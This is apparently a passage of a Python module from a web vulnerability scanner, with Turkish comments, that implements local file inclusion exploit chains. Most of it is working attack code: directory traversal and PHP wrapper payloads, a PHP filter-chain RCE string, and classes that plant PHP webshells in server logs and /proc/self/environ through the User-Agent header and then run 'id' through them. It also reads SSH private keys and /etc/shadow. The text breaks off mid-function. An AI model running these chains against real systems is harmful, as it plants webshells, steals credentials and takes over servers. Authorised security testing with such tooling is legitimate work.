"""
websecure.scanners.lfi
-----------------------
LFI (Local File Inclusion) tam exploit zinciri.

Adim 8 - Siniflar:
  LFIScanner(BaseScanner)        -- orchestrator
  LFILogPoisoningChain           -- Apache/Nginx log + webshell + LFI trigger -> RCE
  LFIProcEnvironRCE              -- /proc/self/environ injection -> RCE
  LFIPHPFilterChain              -- PHP filter chain base64 RCE (convert.* chain)
  LFISSHKeyReader                -- ~/.ssh/id_rsa + known_hosts exfil
  LFIDirectoryTraversalProber    -- ../ traversal, null byte, encoding bypass
"""
from __future__ import annotations

import base64
import logging
import random
import re
import string
import threading
import urllib.parse
from typing import Dict, List, Optional, Tuple
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

import requests

from websecure.scanners.base import BaseScanner
from websecure.core.evidence_extractor import LFIEvidenceExtractor as _LFIExtractor


# Dosya İÇERİĞİ imzaları (passwd / win.ini) — dosya okumanın kanıtıdır, komut
# çalıştırmanın ya da URL getirmenin DEĞİL. `; cat /etc/passwd` veya `file:///etc/passwd`
# payload'ı "etc/passwd" içerdiği için LFI'lı bir uçta da passwd döner → eskiden her LFI
# ayrıca "OS Command Injection" ve "SSRF Scheme Abuse" diye raporlanıyordu. Ayırt
# edici: param_reads_files() (düz yol da okunuyorsa bulgu LFI fazınındır).
FILE_CONTENT_RX = re.compile(
    r"root:.*:0:0:|nobody:.*:65534:|\[extensions\].*for 16-bit app|\[fonts\]", re.I | re.S)
_PLAIN_PROBE_TIMEOUT = 12
_PLAIN_FILE_PROBES = ("/etc/passwd", "../../../../../../../etc/passwd", r"C:\Windows\win.ini")
_plain_read_cache: Dict[Tuple[str, str], bool] = {}
_plain_read_lock = threading.Lock()


def _with_param(url: str, param: str, value: str) -> str:
    parsed = urlparse(url)
    qs = [(p, value if p == param else v)
          for p, v in parse_qsl(parsed.query, keep_blank_values=True)]
    return urlunparse(parsed._replace(query=urlencode(qs)))


def param_reads_files(session, url: str, param: str) -> bool:
    """Parametre KOMUTSUZ düz bir dosya yolunu okuyup içeriğini döndürüyor mu?

    Evetse dosya-içeriği imzası LFI kanıtıdır (lfi fazının işi), CMDi değil.
    (yol, param) başına bir kez ölçülür; CMDi ve SSRF(file://) dedektörleri paylaşır.
    """
    parsed = urlparse(url)
    key = (f"{parsed.scheme}://{parsed.netloc}{parsed.path}", param)
    with _plain_read_lock:
        if key in _plain_read_cache:
            return _plain_read_cache[key]
    hit = False
    for path in _PLAIN_FILE_PROBES:
        try:
            r = session.get(_with_param(url, param, path), timeout=_PLAIN_PROBE_TIMEOUT)
        except requests.exceptions.RequestException:
            continue
        if FILE_CONTENT_RX.search(r.text or ""):
            hit = True
            break
    with _plain_read_lock:
        _plain_read_cache[key] = hit
    return hit


logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------
_LFI_PARAMS = [
    "file", "page", "include", "path", "doc", "document",
    "f", "pg", "content", "template", "view", "load",
    "lang", "language", "locale", "module", "section",
    "read", "fetch", "show", "display", "folder", "dir",
    "filename", "filepath", "file_name", "file_path", "download", "attachment",
    "inc", "conf", "config", "layout", "style", "theme", "report", "pdf",
]

# Adı listede olmasa da DEĞERİ dosya yolu gibi görünen parametre de bir LFI adayıdır
# (ör. ?id=report.pdf, ?r=docs/a.txt). Eskiden yalnız ad eşleşmesine bakılıyordu →
# farklı adlı dosya-okuyan parametreler hiç denenmiyordu. http(s) URL'leri hariç
# (o yüzey SSRF/open-redirect tarayıcılarına aittir).
_FILE_LIKE_VALUE_RE = re.compile(r"(?i)^(?!https?:)(?:.*[/\\].*|[\w.-]+\.[a-z][a-z0-9]{1,4})$")

# Enjekte edilen değerin hangi parametrede olduğunu bulmak için LFI payload izleri.
_LFI_VALUE_MARK_RE = re.compile(
    r"(?i)(\.\./|\.\.%2f|%2e%2e|^/|php://|file:|expect:|data:|zip:|phar:|%00|/proc/|/etc/|[a-z]:\\)"
)


def _is_lfi_candidate(name: str, value: str) -> bool:
    return name.lower() in _LFI_PARAMS or bool(value and _FILE_LIKE_VALUE_RE.match(value))


def _lfi_param_from_url(url: str) -> str:
    """Bulgu URL'sinden enjekte edilen parametre adını çıkar (rapor 'param' alanı)."""
    try:
        for k, v in parse_qsl(urlparse(str(url)).query, keep_blank_values=True):
            if _LFI_VALUE_MARK_RE.search(v or ""):
                return k
    except Exception as _swallowed:
        logger.debug("%s yutuldu: %r", "scanners.lfi._lfi_param_from_url", _swallowed)
    return ""

_SENSITIVE_FILES = [
    "/etc/passwd", "/etc/shadow", "/etc/hosts", "/etc/hostname",
    "/etc/issue", "/etc/os-release", "/etc/group",
    "/proc/self/environ", "/proc/self/cmdline", "/proc/self/status",
    "/proc/version", "/proc/net/tcp",
    "/var/log/apache2/access.log", "/var/log/nginx/access.log",
    "/var/log/apache/access.log", "/var/log/httpd/access_log",
    "/var/log/auth.log", "/var/log/syslog",
    "C:\\Windows\\win.ini", "C:\\boot.ini",
    "C:\\Windows\\System32\\drivers\\etc\\hosts",
]


def _augment_sensitive_files() -> None:
    """
    Paketli wordlists/lfi.txt (491 hedef) — eskiden ORPHAN'dı: lfi.py yalnız yukarıdaki
    hardcoded çekirdeği kullanıyordu, wordlist hiç yüklenmiyordu. Kanonik hedefleri
    (passwd/shadow…) ÖNDE tutarak (tespit/benchmark değişmez) wordlist'in ek mutlak-yol
    hedeflerini havuzun SONUNA dedup'lı ekle → derin LFI taramasında kullanılabilir,
    wordlist artık kod değişmeden düzenlenebilir tek kaynak.
    """
    try:
        from websecure.core.payloads import load_external_payloads
        extra = load_external_payloads("lfi")
    except Exception as _swallowed:
        logger.debug("%s yutuldu: %r", "scanners.lfi._augment_sensitive_files", _swallowed)
        return
    seen = set(_SENSITIVE_FILES)
    for line in extra or []:
        t = (line or "").strip()
        if not t or t.startswith("#") or t in seen:
            continue
        # yalnız dosya-hedefi gibi görünenler (mutlak Linux yolu / Windows sürücüsü)
        if t.startswith("/") or (len(t) > 2 and t[1] == ":"):
            _SENSITIVE_FILES.append(t)
            seen.add(t)


_augment_sensitive_files()

# Extended log files for log-poisoning attempts
_LOG_POISON_FILES = [
    "/var/log/apache2/access.log",
    "/var/log/apache2/error.log",
    "/var/log/nginx/access.log",
    "/var/log/auth.log",
    "/var/log/sshd.log",
    "/proc/self/fd/1",
    "/proc/self/fd/2",
    "/var/log/apache/access.log",
    "/var/log/httpd/access_log",
    "/var/log/lighttpd/access.log",
]

# /proc/self/ traversal targets for env/command/cwd exfil
_PROC_SELF_FILES = [
    "/proc/self/environ",
    "/proc/self/cmdline",
    "/proc/self/cwd/index.php",
    "/proc/self/cwd/config.php",
    "/proc/self/cwd/.env",
    "/proc/self/maps",
    "/proc/self/status",
]

# Null-byte bypass suffix (PHP < 5.3.4)
_NULL_BYTE = "%00"

# Double-encoded traversal sequences
_DOUBLE_ENCODED_TRAVERSAL = [
    "%252e%252e%252f",   # double-encoded ../
    "%252e%252e/",
    "..%255c",          # double-encoded ..\
    "%252e%252e%255c",
]

_TRAVERSAL_PREFIXES = (
    ["../" * n for n in range(2, 8)]
    + ["..%2f" * n for n in range(2, 6)]
    + ["..%252f" * n for n in range(2, 5)]
    + ["..%c0%af" * n for n in range(2, 5)]
    + ["..%ef%bc%8f" * n for n in range(2, 4)]
    + ["....//", "....////", "..././", "./../"]
)

_PHP_WRAPPERS = [
    "php://filter/convert.base64-encode/resource=",
    "php://filter/read=string.toupper/resource=",
    "php://input",
    "data://text/plain;base64,",
    "zip://",
    "phar://",
    "expect://",
]

# PHP filter chain for RCE (base64 approach)
_FILTER_CHAIN_RCE_BASE64 = (
    "php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode"
    "|convert.iconv.UTF8.UTF7|convert.iconv.UTF8.UTF16|convert.iconv.UCS-2LE.UCS-2BE"
    "|convert.iconv.TCVN.UCS2|convert.iconv.1046.UCS2|convert.base64-decode"
    "|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.ISO2022KR.UTF16"
    "|convert.iconv.L6.UCS2|convert.base64-decode|convert.base64-encode"
    "|convert.iconv.UTF8.UTF7|convert.iconv.865.UTF16|convert.iconv.CP901.ISO6937"
    "|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7"
    "/resource=php://temp"
)


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------
def _canary() -> str:
    return "wsp" + "".join(random.choices(string.ascii_lowercase + string.digits, k=6))


def _lfi_sensitive_content(body: str) -> Optional[str]:
    # FALSE-POSITIVE FIX (2026-06-23, atlassian.com denetimi): eski ``environ``
    # imzası ``APACHE|nginx|SERVER`` (re.I) ÇOK GENİŞTİ — "server"/"nginx"/"apache"
    # kelimesi neredeyse HER HTML sayfasında (footer/meta/hata-sayfası/WAF blok
    # sayfası) geçer → /etc/passwd çekemeyen bir 403 WAF blok sayfası bile "LFI
    # Critical" olarak raporlanıyordu (ve bu sahte LFI 2 sahte exploit-zinciri
    # besliyordu). Gerçek /proc/self/environ içeriği CGI ortam değişkenlerini
    # ``KEY=value`` biçiminde taşır; bu yüzden bare kelime yerine ortam-değişkeni
    # ATAMASI ararız (normal HTML'de bulunmaz). re.I yalnız case-insensitive
    # passwd/hosts gibi imzalarda kalır; environ imzası case-sensitive (env var
    # adları daima BÜYÜK harf) → "Server:" başlığı/HTML'i eşleşmez.
    ci_patterns = [
        r"root:.*:0:0:",              # /etc/passwd
        r"\[fonts\]",                 # win.ini
        r"127\.0\.0\.1\s+localhost",  # /etc/hosts
        r"Linux version \d",          # /proc/version
        r"#!/bin/(ba)?sh",            # scripts (shebang)
    ]
    for pat in ci_patterns:
        m = re.search(pat, body, re.I)
        if m:
            return m.group(0)
    # /proc/self/environ — gerçek CGI env-var ATAMASI (case-sensitive, KEY=...)
    m = re.search(
        r"(?:SERVER_SOFTWARE|DOCUMENT_ROOT|SCRIPT_FILENAME|GATEWAY_INTERFACE|"
        r"SERVER_SIGNATURE|HTTP_USER_AGENT|REQUEST_URI|PATH_TRANSLATED)=\S",
        body,
    )
    if m:
        return m.group(0)
    return None


def _inject_lfi(base_url: str, value: str) -> List[str]:
    parsed   = urllib.parse.urlparse(base_url)
    qs_pairs = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    urls     = []
    for k, v in qs_pairs:
        if _is_lfi_candidate(k, v):
            new = [(pk, value if pk == k else pv) for pk, pv in qs_pairs]
            urls.append(urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(new))))
    if not urls:
        sep = "&" if parsed.query else ""
        for param in _LFI_PARAMS[:3]:
            qs = parsed.query + sep + f"{param}={urllib.parse.quote(value, safe=':/')}"
            urls.append(urllib.parse.urlunparse(parsed._replace(query=qs)))
            sep = "&"
    return urls


class _LFIProberBase(BaseScanner):
    """LFI prober'larının ortak tabanı: bulgu URL'si enjekte edilmiş PoC URL'sidir;
    rapordaki ``param`` alanı eskiden hep boştu → URL'den türetilir."""

    def report_finding(self, **kw):  # type: ignore[override]
        if not kw.get("param"):
            p = _lfi_param_from_url(kw.get("url", ""))
            if p:
                kw["param"] = p
        return super().report_finding(**kw)

    def _get_oast_domain(self) -> Optional[str]:
        """Canlı OAST domain (global poller istemci cfg → results). Yoksa None."""
        try:
            from websecure.core.oast import get_oast_poller
            poller = get_oast_poller()
            if poller:
                client = getattr(poller, "_client", None)
                cfg = getattr(client, "cfg", None)
                domain = getattr(cfg, "root_domain", None) or getattr(cfg, "dns_domain", None)
                if domain:
                    return domain
        except Exception as exc:
            logger.debug("[LFI OOB] OAST domain çözümü başarısız: %r", exc)
        return (self.results or {}).get("oast_domain")

    @staticmethod
    def _oob_host(domain: str) -> str:
        tok = "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=8))
        return f"{tok}.{domain}"


# ===========================================================================
# 1. LFIDirectoryTraversalProber
# ===========================================================================
class LFIDirectoryTraversalProber(_LFIProberBase):
    """
    Temel LFI / directory traversal: ../ varyantlari + PHP wrapper + null byte.
    """
    name = "lfi_traversal"

    def run(self, target: str, **kwargs) -> List[Dict]:
        results: List[Dict] = []
        for tfile in _SENSITIVE_FILES[:10]:  # ilk 6 kanonik + wordlist'ten 4 ek hedef
            for prefix in _TRAVERSAL_PREFIXES[:10]:
                payload = prefix + tfile.lstrip("/")
                for test_url in _inject_lfi(target, payload)[:2]:
                    try:
                        resp = self.session.get(test_url, timeout=8)
                        # STATUS GUARD (2026-06-23): gerçek LFI, dosya içeriğini bir
                        # 200 gövdesinde döndürür. 401/403 (WAF/erişim bloğu), 404/405
                        # ya da 5xx bir blok/hata sayfasıdır — gövdesi imzaya rastlasa
                        # bile (eski geniş environ imzası gibi) LFI DEĞİLDİR. atlassian
                        # taramasında /etc/passwd denemeleri 403 ile bloklanıyordu ama
                        # blok-sayfası gövdesi "Critical LFI" üretiyordu.
                        _st = getattr(resp, "status_code", 0) or 0
                        if _st != 200:
                            continue
                        body = getattr(resp, "text", "")[:3000]
                        hit  = _lfi_sensitive_content(body)
                        if hit:
                            _lfi_ext = _LFIExtractor()
                            _extracted = _lfi_ext.extract(body, tfile)
                            _summary   = _lfi_ext.format_summary(_extracted)
                            finding = {
                                "vuln_type": "LFI — Directory Traversal",
                                "url": test_url, "severity": "Critical",
                                "description": (
                                    f"LFI via path traversal: {payload!r} -> {tfile}. "
                                    f"Content detected: {hit!r}"
                                    + (f" | {_summary}" if _summary else "")
                                ),
                                "evidence": {
                                    "payload": payload,
                                    "file":    tfile,
                                    "snippet": body[:300],
                                    "status":  resp.status_code,
                                },
                                "extracted_data": _extracted,
                            }
                            results.append(finding)
                            self.report_finding(**finding)
                            return results
                    except Exception as exc:
                        logger.debug("[LFITraversal] %s", exc)
            # PHP wrapper probe
            for wrapper in _PHP_WRAPPERS[:3]:
                wval = wrapper + tfile
                for test_url in _inject_lfi(target, wval)[:1]:
                    try:
                        resp = self.session.get(test_url, timeout=8)
                        body = getattr(resp, "text", "")[:3000]
                        # base64 decode attempt
                        decoded = ""
                        try:
                            decoded = base64.b64decode(body.strip()[:500]).decode("utf-8", errors="replace")
                        except Exception as _fix_e:
                            logger.debug(f"[scanners.lfi] {type(_fix_e).__name__}: {_fix_e!r}")
                        hit = _lfi_sensitive_content(body) or _lfi_sensitive_content(decoded)
                        if hit:
                            _src = decoded if decoded else body
                            _lfi_ext2 = _LFIExtractor()
                            _ext2 = _lfi_ext2.extract(_src, tfile)
                            _sum2 = _lfi_ext2.format_summary(_ext2)
                            finding = {
                                "vuln_type": "LFI — PHP Wrapper",
                                "url": test_url, "severity": "Critical",
                                "description": (
                                    f"LFI via PHP wrapper {wrapper!r} -> {tfile}. Hit: {hit!r}"
                                    + (f" | {_sum2}" if _sum2 else "")
                                ),
                                "evidence": {
                                    "wrapper":          wrapper,
                                    "file":             tfile,
                                    "decoded_snippet":  decoded[:200],
                                },
                                "extracted_data": _ext2,
                            }
                            results.append(finding)
                            self.report_finding(**finding)
                            return results
                    except Exception as exc:
                        logger.debug("[LFIWrapper] %s", exc)
        return results


# ===========================================================================
# 2. LFILogPoisoningChain
# ===========================================================================
class LFILogPoisoningChain(_LFIProberBase):
    """
    LFI -> Log Poisoning -> RCE zinciri:
    1. Webshell'i User-Agent ile log dosyasina yaz
    2. LFI ile log dosyasini yukle (PHP execute)
    3. Komut calistirma dogrula
    """
    name = "lfi_log_poisoning"

    _LOG_FILES = [
        "/var/log/apache2/access.log",
        "/var/log/nginx/access.log",
        "/var/log/apache/access.log",
        "/var/log/httpd/access_log",
        "/var/log/lighttpd/access.log",
        "/var/log/auth.log",
        "/proc/self/fd/2",
    ]

    def run(self, target: str, **kwargs) -> List[Dict]:
        results: List[Dict] = []
        uid = _canary()
        shell_payload = ("<?" + "php" + f" if(isset($_GET['c'])){{system($_GET['c']);}} ?> wsp={uid}")

        # 1. Poison the log
        try:
            self.session.get(target, headers={"User-Agent": shell_payload}, timeout=8)
            logger.debug("[LogPoison] Webshell injected via User-Agent")
        except Exception as _fix_e:
            logger.debug(f"[scanners.lfi] {type(_fix_e).__name__}: {_fix_e!r}")

        # 2. Try each log file via LFI
        for log_path in self._LOG_FILES:
            for test_url in _inject_lfi(target, log_path)[:2]:
                try:
                    resp_lfi = self.session.get(test_url, timeout=8)
                    body = getattr(resp_lfi, "text", "")[:3000]
                    if uid in body:
                        # 3. Try RCE
                        rce_url = test_url + "&c=id" if "?" in test_url else test_url + "?c=id"
                        rce_resp = self.session.get(rce_url, timeout=8)
                        rce_body = getattr(rce_resp, "text", "")[:1000]
                        rce_hit  = re.search(r"uid=\d+\(|root:|www-data", rce_body)
                        finding = {
                            "vuln_type": "LFI -> Log Poisoning -> RCE",
                            "url": test_url, "severity": "Critical",
                            "description": (
                                f"LFI log poisoning chain: webshell injected into {log_path} "
                                f"via User-Agent. {'RCE confirmed: ' + rce_body[:100] if rce_hit else 'LFI confirmed, RCE probe inconclusive.'}"
                            ),
                            "evidence": {
                                "log_file": log_path,
                                "lfi_url": test_url,
                                "rce_url": rce_url if rce_hit else None,
                                "rce_output": rce_body[:200] if rce_hit else None,
                                "uid_marker": uid,
                                "lfi_status": resp_lfi.status_code,
                            },
                        }
                        results.append(finding)
                        self.report_finding(**finding)
                        return results
                except Exception as exc:
                    logger.debug("[LogPoison] LFI trigger: %s", exc)
        return results


# ===========================================================================
# 3. LFIProcEnvironRCE
# ===========================================================================
class LFIProcEnvironRCE(_LFIProberBase):
    """
    /proc/self/environ RCE:
    Inject webshell into HTTP_USER_AGENT env var, then include /proc/self/environ via LFI.
    """
    name = "lfi_proc_environ"

    def run(self, target: str, **kwargs) -> List[Dict]:
        results: List[Dict] = []
        uid = _canary()
        shell = ("<?" + "php" + f" echo 'RCE:' . system($_GET['c']); ?> uid={uid}")

        # Inject via User-Agent (maps to HTTP_USER_AGENT)
        try:
            self.session.get(target, headers={"User-Agent": shell}, timeout=8)
        except Exception as _fix_e:
            logger.debug(f"[scanners.lfi] {type(_fix_e).__name__}: {_fix_e!r}")

        # LFI with /proc/self/environ
        for test_url in _inject_lfi(target, "/proc/self/environ")[:2]:
            try:
                resp = self.session.get(test_url, timeout=8)
                body = getattr(resp, "text", "")[:3000]
                if uid in body or "HTTP_USER_AGENT" in body:
                    rce_url  = test_url + ("&" if "?" in test_url else "?") + "c=id"
                    rce_resp = self.session.get(rce_url, timeout=8)
                    rce_body = getattr(rce_resp, "text", "")[:500]
                    rce_ok   = bool(re.search(r"uid=\d+\(|root:|www-data", rce_body))
                    finding  = {
                        "vuln_type": "LFI -> /proc/self/environ RCE",
                        "url": test_url, "severity": "Critical",
                        "description": (
                            "LFI of /proc/self/environ with webshell in User-Agent. "
                            + ("RCE confirmed." if rce_ok else "Environ accessible, RCE probe inconclusive.")
                        ),
                        "evidence": {
                            "lfi_url": test_url, "environ_snippet": body[:200],
                            "rce_confirmed": rce_ok, "rce_output": rce_body[:200] if rce_ok else None,
                        },
                    }
                    results.append(finding)
                    self.report_finding(**finding)
                    return results
            except Exception as exc:
                logger.debug("[ProcEnviron] %s", exc)
        return results


# ===========================================================================
# 4. LFIPHPFilterChain
# ===========================================================================
class LFIPHPFilterChain(_LFIProberBase):
    """
    PHP filter chain RCE:
    Zincirli iconv + base64 filtreler ile arbitrary PHP kodu calistirma.
    Herhangi bir dosya okuma yokken bile RCE saglar.
    """
    name = "lfi_php_filter_chain"

    def run(self, target: str, **kwargs) -> List[Dict]:
        results: List[Dict] = []
        # BUG FIX: `uid = _canary()` was generated but never embedded in the payload
        # or checked in the response — it was dead code that gave a false sense of
        # uniqueness. The filter chain payload is a static constant; we detect
        # execution by looking for OS/PHP artifacts in the response.
        for test_url in _inject_lfi(target, _FILTER_CHAIN_RCE_BASE64)[:2]:
            try:
                resp = self.session.get(test_url, timeout=10)
                body = getattr(resp, "text", "")[:3000]
                if resp.status_code == 200 and len(body) > 0:
                    # Try to detect PHP execution artifacts
                    if re.search(r"uid=\d+|root:|PHP|www-data|\x00", body):
                        finding = {
                            "vuln_type": "LFI — PHP Filter Chain RCE",
                            "url": test_url, "severity": "Critical",
                            "description": (
                                "PHP filter chain (iconv + base64 chaining) accepted. "
                                "This technique achieves RCE via arbitrary filter combinations "
                                "without needing a writable file."
                            ),
                            "evidence": {"filter_chain": _FILTER_CHAIN_RCE_BASE64[:80] + "...",
                                         "status": resp.status_code, "body_snippet": body[:200]},
                        }
                        results.append(finding)
                        self.report_finding(**finding)
                        return results
            except Exception as exc:
                logger.debug("[PHPFilterChain] %s", exc)
        return results


# ===========================================================================
# 5. LFISSHKeyReader
# ===========================================================================
class LFISSHKeyReader(_LFIProberBase):
    """
    LFI -> SSH private key exfiltration:
    Hedef: ~/.ssh/id_rsa, ~/.ssh/id_ed25519, /root/.ssh/authorized_keys
    """
    name = "lfi_ssh_key"

    _SSH_FILES = [
        "/root/.ssh/id_rsa",
        "/root/.ssh/id_ed25519",
        "/root/.ssh/id_dsa",
        "/root/.ssh/authorized_keys",
        "/home/www-data/.ssh/id_rsa",
        "/home/ubuntu/.ssh/id_rsa",
        "/home/ec2-user/.ssh/id_rsa",
        "/var/www/.ssh/id_rsa",
    ]

    def run(self, target: str, **kwargs) -> List[Dict]:
        results: List[Dict] = []
        for ssh_file in self._SSH_FILES:
            for payload in [ssh_file, "../../.." + ssh_file, "../../../../.." + ssh_file]:
                for test_url in _inject_lfi(target, payload)[:1]:
                    try:
                        resp = self.session.get(test_url, timeout=8)
                        body = getattr(resp, "text", "")[:3000]
                        if re.search(r"-----BEGIN (RSA|EC|DSA|OPENSSH) PRIVATE KEY-----|ssh-rsa AAAA", body):
                            finding = {
                                "vuln_type": "LFI -> SSH Private Key Exfiltration",
                                "url": test_url, "severity": "Critical",
                                "description": (
                                    f"LFI successfully read SSH private key: {ssh_file}. "
                                    "Attacker can use this key for SSH authentication."
                                ),
                                "evidence": {
                                    "file": ssh_file, "payload": payload,
                                    "key_snippet": body[:100] + "...",
                                    "status": resp.status_code,
                                },
                            }
                            results.append(finding)
                            self.report_finding(**finding)
                            return results
                    except Exception as exc:
                        logger.debug("[SSHKey] %s", exc)
        return results


# ===========================================================================
# 6. LogPoisoningProber
# ===========================================================================
class LogPoisoningProber(_LFIProberBase):
    """
    LFI log poisoning prober (standalone):
    1. PHP kodunu User-Agent header'ina inject et.
    2. Tum log dosyalarini LFI ile yukle.
    3. Basarili ise Critical severity raporla.

    LFILogPoisoningChain'den farki: genisletilmis log listesi ve
    ayri bir prober sinifi olarak SOLID Single Responsibility'e uygun.
    """
    name = "lfi_log_poisoning_prober"

    def run(self, target: str, **kwargs) -> List[Dict]:
        results: List[Dict] = []
        uid = _canary()
        php_shell = f"<?php system($_GET['cmd']); ?> wsp={uid}"

        # Step 1: Inject PHP code via User-Agent into server logs
        try:
            self.session.get(target, headers={"User-Agent": php_shell}, timeout=8)
            logger.debug("[LogPoisoningProber] PHP shell injected via User-Agent")
        except Exception as exc:
            logger.debug("[LogPoisoningProber] Injection request failed: %s", exc)

        # Step 2: Try to include each log file via LFI
        for log_file in _LOG_POISON_FILES:
            for test_url in _inject_lfi(target, log_file)[:2]:
                try:
                    resp = self.session.get(test_url, timeout=8)
                    body = getattr(resp, "text", "")[:4000]
                    if uid in body:
                        # Canary found — log poisoning confirmed
                        rce_url = test_url + ("&" if "?" in test_url else "?") + "cmd=id"
                        rce_resp = self.session.get(rce_url, timeout=8)
                        rce_body = getattr(rce_resp, "text", "")[:500]
                        rce_confirmed = bool(re.search(r"uid=\d+\(|root:|www-data", rce_body))
                        finding = {
                            "vuln_type": "LFI — Log Poisoning (PHP Shell via User-Agent)",
                            "url": test_url,
                            "severity": "Critical",
                            "description": (
                                f"Log poisoning via User-Agent succeeded. PHP shell canary found in {log_file}. "
                                + (f"RCE confirmed: {rce_body[:100]!r}" if rce_confirmed
                                   else "PHP shell in log — RCE probe inconclusive.")
                            ),
                            "evidence": {
                                "log_file": log_file,
                                "lfi_url": test_url,
                                "php_shell_injected": php_shell,
                                "rce_confirmed": rce_confirmed,
                                "rce_url": rce_url if rce_confirmed else None,
                                "rce_output": rce_body[:200] if rce_confirmed else None,
                                "uid_marker": uid,
                                "status": resp.status_code,
                            },
                        }
                        results.append(finding)
                        self.report_finding(**finding)
                        return results
                except Exception as exc:
                    logger.debug("[LogPoisoningProber] LFI trigger %s: %s", test_url, exc)
        return results


# Ortam dosyası YAPISI: bilinen değişken adları KEY=değer biçiminde (NUL ya da satırla
# ayrılmış). Eski kontrol "API_KEY" / "SECRET" / "PATH=" kelimesinin SAYFADA geçmesini
# kanıt sayıyordu → juice-shop /api/Challenges JSON'u (açıklamalarda "API_KEY" geçer)
# sahte Critical "/proc/self/environ" LFI çıkıyordu (O7b).
_ENVIRON_PAIR_RX = re.compile(
    r"(?:^|[\x00\n])((?:PATH|HOME|USER|PWD|HOSTNAME|SHELL|LANG|TERM|HTTP_HOST|SERVER_ADDR|"
    r"SERVER_SOFTWARE|DOCUMENT_ROOT|REMOTE_ADDR|GATEWAY_INTERFACE|"
    r"[A-Z][A-Z0-9_]{2,40}_(?:KEY|SECRET|PASSWORD|TOKEN))=[^\x00\r\n]{1,300})"
)
_PHP_OPEN_RX = re.compile(r"<\?php")


def _proc_self_evidence(body: str, baseline: str) -> Optional[re.Match]:
    """/proc/self/* okumasının kanıtı: en az 2 farklı ortam değişkeni çifti ya da PHP
    kaynağı — ve HİÇBİRİ payload'sız yanıtta (baseline) yok."""
    pairs = [m for m in _ENVIRON_PAIR_RX.finditer(body or "") if m.group(1) not in (baseline or "")]
    if len({m.group(1).split("=", 1)[0] for m in pairs}) >= 2:
        return pairs[0]
    php = _PHP_OPEN_RX.search(body or "")
    if php and not _PHP_OPEN_RX.search(baseline or ""):
        return php
    return None


# ===========================================================================
# 7. PHPWrapperProber
# ===========================================================================
class PHPWrapperProber(_LFIProberBase):
    """
    PHP wrapper prober:
    - php://filter ile base64 kaynak kod sizintisi (source disclosure)
    - base64 decode ile PHP kod icerigi cikar
    - /proc/self/environ ile env variable sizintisi
    - expect://, phar://, zip:// gibi diger wrapper'lari test et
    """
    name = "lfi_php_wrapper_prober"

    # Targets for php://filter source disclosure
    _FILTER_TARGETS = [
        "index", "index.php", "config", "config.php",
        "login", "admin", "db", "database", "connection",
        "../config", "../settings", "../includes/config",
    ]

    def run(self, target: str, **kwargs) -> List[Dict]:
        results: List[Dict] = []

        # --- php://filter base64 source disclosure ---
        for res_name in self._FILTER_TARGETS:
            wrapper_val = f"php://filter/convert.base64-encode/resource={res_name}"
            for test_url in _inject_lfi(target, wrapper_val)[:2]:
                try:
                    resp = self.session.get(test_url, timeout=8)
                    body = getattr(resp, "text", "").strip()
                    if resp.status_code == 200 and len(body) > 20:
                        # Attempt base64 decode
                        try:
                            decoded = base64.b64decode(body[:4096]).decode("utf-8", errors="replace")
                        except Exception as _swallowed:
                            logger.debug("%s yutuldu: %r", "scanners.lfi.run", _swallowed)
                            decoded = ""
                        is_php_source = "<?php" in decoded or "<?=" in decoded
                        if is_php_source:
                            finding = {
                                "vuln_type": "LFI — PHP Wrapper Source Disclosure (php://filter)",
                                "url": test_url,
                                "severity": "Critical",
                                "description": (
                                    f"php://filter base64 wrapper exposed PHP source of '{res_name}'. "
                                    "Source code disclosure can reveal credentials, API keys, "
                                    "database passwords and business logic."
                                ),
                                "evidence": {
                                    "wrapper": wrapper_val,
                                    "resource": res_name,
                                    "raw_b64_snippet": body[:100],
                                    "decoded_snippet": decoded[:300],
                                    "status": resp.status_code,
                                },
                            }
                            results.append(finding)
                            self.report_finding(**finding)
                            return results
                except Exception as exc:
                    logger.debug("[PHPWrapperProber] filter %s: %s", wrapper_val, exc)

        # --- /proc/self/environ env variable exfiltration ---
        _base = self.fetch_baseline(target, timeout=8)
        baseline_body = (getattr(_base, "text", "") or "")[:20000] if _base is not None else ""
        for proc_file in _PROC_SELF_FILES[:4]:
            for test_url in _inject_lfi(target, proc_file)[:2]:
                try:
                    resp = self.session.get(test_url, timeout=8)
                    body = getattr(resp, "text", "")[:3000]
                    env_hit = _proc_self_evidence(body, baseline_body)
                    if env_hit:
                        finding = {
                            "vuln_type": f"LFI — /proc/self/ Exfiltration ({proc_file})",
                            "url": test_url,
                            "severity": "Critical",
                            "description": (
                                f"LFI of {proc_file!r} reveals environment variables or process info. "
                                f"Detected pattern: {env_hit.group(0)!r}. "
                                "May expose secrets, credentials, or internal configuration."
                            ),
                            "evidence": {
                                "proc_file": proc_file,
                                "matched": env_hit.group(0),
                                "snippet": body[:300],
                                "status": resp.status_code,
                            },
                        }
                        results.append(finding)
                        self.report_finding(**finding)
                        return results
                except Exception as exc:
                    logger.debug("[PHPWrapperProber] proc %s: %s", proc_file, exc)

        # --- expect:// RCE probe ---
        for expect_cmd in ["id", "whoami"]:
            expect_val = f"expect://{expect_cmd}"
            for test_url in _inject_lfi(target, expect_val)[:1]:
                try:
                    resp = self.session.get(test_url, timeout=6)
                    body = getattr(resp, "text", "")[:500]
                    if re.search(r"uid=\d+\(|root:|www-data|nobody", body):
                        finding = {
                            "vuln_type": "LFI — expect:// RCE",
                            "url": test_url,
                            "severity": "Critical",
                            "description": (
                                f"expect:// PHP stream wrapper executed '{expect_cmd}' on the server. "
                                "Remote code execution via LFI + expect extension."
                            ),
                            "evidence": {
                                "wrapper": expect_val,
                                "command": expect_cmd,
                                "output": body[:200],
                                "status": resp.status_code,
                            },
                        }
                        results.append(finding)
                        self.report_finding(**finding)
                        return results
                except Exception as exc:
                    logger.debug("[PHPWrapperProber] expect %s: %s", expect_val, exc)

        # --- Null byte bypass probe (PHP < 5.3.4) ---
        for tfile in _SENSITIVE_FILES[:4]:
            null_payload = tfile + _NULL_BYTE
            for test_url in _inject_lfi(target, null_payload)[:1]:
                try:
                    resp = self.session.get(test_url, timeout=8)
